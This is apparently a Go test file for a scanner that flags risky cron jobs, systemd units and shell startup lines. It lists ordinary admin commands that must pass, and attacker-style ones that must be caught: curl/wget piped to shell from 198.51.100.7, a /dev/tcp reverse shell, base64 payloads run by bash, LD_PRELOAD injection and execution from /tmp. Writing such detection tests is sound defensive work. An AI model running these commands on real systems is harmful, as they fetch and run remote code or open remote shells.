package baseline

import "testing"

// Jobs and shell lines as people write them, and what attackers write. Many
// ordinary jobs name a temporary folder; only running something from one counts.
func TestRiskyFirstScanOnCommonLines(t *testing.T) {
	cron := func(c string) Item {
		return Item{Kind: KindCron, Key: "k", Data: map[string]string{"source": "/etc/cron.d/x", "user": "root", "schedule": "* * * * *", "command": c}}
	}
	unit := func(c string) Item {
		return Item{Kind: KindUnit, Key: "u", Data: map[string]string{"path": "/etc/systemd/system/x.service", "commands": "ExecStart=" + c, "exec_start": c}}
	}
	for _, c := range []string{
		`"/root/.acme.sh"/acme.sh --cron --home "/root/.acme.sh" > /dev/null`,
		`php /var/www/app/artisan schedule:run >> /tmp/schedule.log 2>&1`,
		`cd /var/www/app && php artisan schedule:run >> /dev/null 2>&1`,
		`/usr/bin/php /var/www/nextcloud/cron.php`,
		`/usr/bin/python3 /opt/backup/run.py --work /tmp/backup`,
		`python3 /opt/report.py > /tmp/report.log 2>&1`,
		`/bin/bash -c "/opt/report.sh > /tmp/report.log 2>&1"`,
		`bash /opt/scripts/clean.sh /tmp/uploads`,
		`/usr/bin/flock -n /tmp/sync.lock /usr/local/bin/sync.sh`,
		`flock -n /tmp/sync.lock php /srv/app/bin/console app:sync`,
		`mysqldump --all-databases | gzip > /tmp/db.sql.gz && aws s3 mv /tmp/db.sql.gz s3://backups/`,
		`pg_dump app | gzip > /var/tmp/app.gz`,
		`curl -fsS -m 10 --retry 5 https://hc-ping.com/11111111-2222 > /dev/null`,
		`/usr/local/bin/backup.sh && curl -fsS https://hc-ping.com/11111111-2222`,
		`wget -q -O /dev/null https://example.com/wp-cron.php?doing_wp_cron`,
		`curl -s https://example.com/wp-cron.php > /dev/null 2>&1`,
		`find /tmp -type f -name 'sess_*' -mmin +60 -delete`,
		`rm -rf /tmp/cache/*`,
		`rsync -a --delete /srv/ backup@10.0.0.2:/srv/`,
		`/usr/bin/certbot renew --quiet --deploy-hook "systemctl reload nginx"`,
		`docker system prune -af`,
		`docker exec db sh -c 'mysqldump app > /tmp/app.sql'`,
		`/home/deploy/.local/bin/backup --all`,
		`/home/deploy/.rbenv/shims/bundle exec rake jobs`,
		`/bin/bash -l -c 'cd /var/www/app/current && bundle exec rake -s sitemap:refresh'`,
		`/home/deploy/.nvm/versions/node/v20/bin/node /srv/app/job.js`,
		`[ -x /usr/local/bin/maldet ] && /usr/local/bin/maldet -b -r /home 1 >> /dev/null`,
		`test -x /usr/sbin/anacron || run-parts /etc/cron.daily`,
		`echo "$(date) ok" >> /tmp/heartbeat`,
		`ssh -i /root/.ssh/backup backup@10.0.0.2 'ls /tmp/'`,
		`perl /usr/share/awstats/tools/update.pl now -configdir=/etc/awstats > /tmp/awstats.log`,
		`TMPDIR=/var/tmp/ /usr/bin/python3 /usr/local/bin/s3sync`,
		`sh /opt/db/dump.sh`,
		`cd /opt/zabbix && ./housekeeping.sh 2>&1 | tee -a /tmp/hk.log`,
		`/usr/bin/env python3 /srv/etl/load.py --tmp-dir=/var/tmp/etl`,
		`sudo -u postgres pg_dumpall -f /var/tmp/all.sql`,
		`su - oracle -c "/u01/scripts/rman.sh" > /tmp/rman.out`,
		`cd /tmp && rm -f core.*`,
		`cd /tmp && tar czf /backup/logs.tgz app-logs`,
		`timeout 300 bash /usr/local/sbin/check.sh 1>/var/tmp/check.out 2>/var/tmp/check.err`,
		`/usr/bin/nice -n 19 /usr/bin/ionice -c2 -n7 /usr/local/bin/snapshot`,
		`for i in /tmp/upload/*.csv; do /opt/import.sh "$i"; done`,
		`if [ -e /tmp/maintenance ]; then exit 0; fi; /opt/run-jobs`,
		`python3 manage.py clearsessions >/tmp/cs.log`,
		`/opt/venv/bin/python -m app.tasks --cache /tmp/cache`,
		`node /srv/app/cron.js > /tmp/node.log 2>&1`,
		`Rscript /srv/r/report.R /tmp/out.pdf`,
		`java -Djava.io.tmpdir=/var/tmp/ -jar /opt/app/app.jar`,
		`/bin/sh -c 'test -f /tmp/reindex && /opt/search/reindex.sh; rm -f /tmp/reindex'`,
		`sh -c "echo 3 > /proc/sys/vm/drop_caches"`,
		`bash -lc "source /opt/env.sh; /opt/run.sh --out /tmp/result"`,
		`perl -e 'print time' > /tmp/stamp`,
		`php -d memory_limit=512M /var/www/m2/bin/magento cron:run 2>&1 | grep -v "Ran jobs" >> /var/www/m2/var/log/cron.log`,
		`sqlite3 /srv/a.db ".backup /tmp/a.db"`,
		`cat /tmp/list.txt | xargs -n1 /usr/local/bin/process`,
	} {
		if RiskyFirstScan(cron(c)) || RiskyFirstScan(unit(c)) {
			t.Errorf("false alarm: %s", c)
		}
	}
	for _, c := range []string{
		`/tmp/x`, `/dev/shm/.k/run`, `sh /tmp/x.sh`, `bash /var/tmp/.a`, `python3 /dev/shm/m.py`, `php /tmp/s.php`,
		`bash -c /tmp/x`, `bash -c "/tmp/x -q"`, `sh -c 'cd /tmp/ && ./x'`, `cd /tmp/.x && ./run`, `sh -c 'chmod +x /tmp/a; /tmp/a'`,
		`curl -s http://198.51.100.7/a | sh`, `wget -qO- http://198.51.100.7/a | bash`, `curl -o /tmp/a http://198.51.100.7/a && sh /tmp/a`,
		`curl http://198.51.100.7/a -o /tmp/a; chmod 755 /tmp/a; /tmp/a`,
		`python3 -c 'import os;os.system("/tmp/x")'`, `python3 -c "exec(open('/tmp/x').read())"`, `perl -e 'do "/tmp/x"'`, `php -r 'include "/tmp/x";'`,
		`bash < /tmp/x`, `sh -c '. /tmp/x'`, `bash --rcfile /tmp/x -i`, `flock -n /tmp/l /tmp/x`, `nohup /tmp/x &`, `true; /tmp/x`, `true && /dev/shm/x`,
		`bash -i >& /dev/tcp/198.51.100.7/443 0>&1`, `echo aGk= | base64 -d | bash`, `cat /tmp/x | sh`,
		`LD_PRELOAD=/tmp/a.so /usr/sbin/cron`, `bash -x /tmp/x`, `python3 -u /tmp/x.py > /tmp/log`, `php -f /tmp/x`, `perl -I/tmp/x /opt/a.pl`, `php /opt/a.php; /tmp/x > /tmp/log`,
		`cd /var/tmp; ./.c`, `sh -c "cd /dev/shm; nohup ./m &"`, `/usr/bin/env python3 /tmp/z`, `env -i /tmp/z`,
		`sudo -u www-data /tmp/z`, `timeout 5 bash /tmp/z`, `[ -f /tmp/z ] && /tmp/z`, `if true; then /dev/shm/z; fi`, `x=$(/tmp/z)`, "echo `/var/tmp/z`",
		`/usr/bin/../../tmp/z`, `//tmp/z`, `bash -c 'exec /tmp/z'`, `bash -ic "/tmp/z"`, `perl /var/tmp/z.pl`, `bash <(cat /tmp/z)`, `python3 - < /tmp/z`,
		`cat /tmp/z | base64 -d | sh`, `source /tmp/z; true`, `flock /var/lock/a -c /tmp/z`, `nice -n 5 /tmp/z`, `ionice -c3 /tmp/z`,
		`cp /tmp/z /usr/bin/z2; chmod 4755 /tmp/z; /tmp/z -p`, `>/dev/null /tmp/z`, `/tmp/z>/dev/null 2>&1`, `sh /opt/run.sh; . /tmp/z`,
		`busybox sh /tmp/z`, `su -c /tmp/z`, `su - root -c "/tmp/z"`, `/lib64/ld-linux-x86-64.so.2 /tmp/z`, `find / -maxdepth 0 -exec /tmp/z \;`, `echo a | xargs /tmp/z`,
		`setsid -f /tmp/z`, `stdbuf -o0 /tmp/z`, `node /tmp/z.js`, `awk 'BEGIN{system("/tmp/z")}'`, `bash /tmp/z`, `python3 -W ignore /tmp/z.py`, `sudo /tmp/z`, `doas /tmp/z`,
	} {
		if !RiskyFirstScan(cron(c)) || !RiskyFirstScan(unit(c)) {
			t.Errorf("missed: %s", c)
		}
	}
	for _, c := range []string{
		`export NVM_DIR="$HOME/.nvm"`, `source ~/.oh-my-zsh/oh-my-zsh.sh`, `eval "$(starship init bash)"`, `eval "$(direnv hook bash)"`,
		`eval "$(pyenv init -)"`, `[[ -s "$HOME/.rvm/scripts/rvm" ]] && source "$HOME/.rvm/scripts/rvm"`, `source <(kubectl completion bash)`,
		`__conda_setup="$('/home/a/miniconda3/bin/conda' 'shell.bash' 'hook' 2> /dev/null)"`, `[ -f ~/.fzf.bash ] && source ~/.fzf.bash`,
		`eval "$(ssh-agent -s)" > /dev/null`, `alias ll='ls -la'`, `export HISTFILESIZE=20000`, `alias sudo='sudo '`, `eval "$(/home/linuxbrew/.linuxbrew/bin/brew shellenv)"`,
		`alias weather='curl wttr.in'`, `alias myip='curl -s https://ifconfig.me'`, `export SSH_AUTH_SOCK=/tmp/ssh-agent.sock`, `exec > >(tee /tmp/login.log) 2>&1`,
		`if [ -f /tmp/.motd ]; then cat /tmp/.motd; fi`, `trap 'rm -f /tmp/x.$$' EXIT`, `export PATH="$HOME/.local/bin:$PATH"`, `alias sudo='sudo -E'`, `alias ssh='ssh -A'`, `PROMPT_COMMAND='history -a'`,
		`alias ssh='TERM=xterm-256color ssh'`, `alias serve='python3 -m http.server'`, `complete -C /usr/local/bin/aws_completer aws`, `alias dps='docker ps --format "{{.Names}}"'`,
	} {
		for _, p := range []string{"/home/a/.bashrc", "/etc/profile.d/x.sh"} {
			if RiskyFirstScan(autorunItem(t, p, c)) {
				t.Errorf("false alarm in %s: %s", p, c)
			}
		}
	}
}
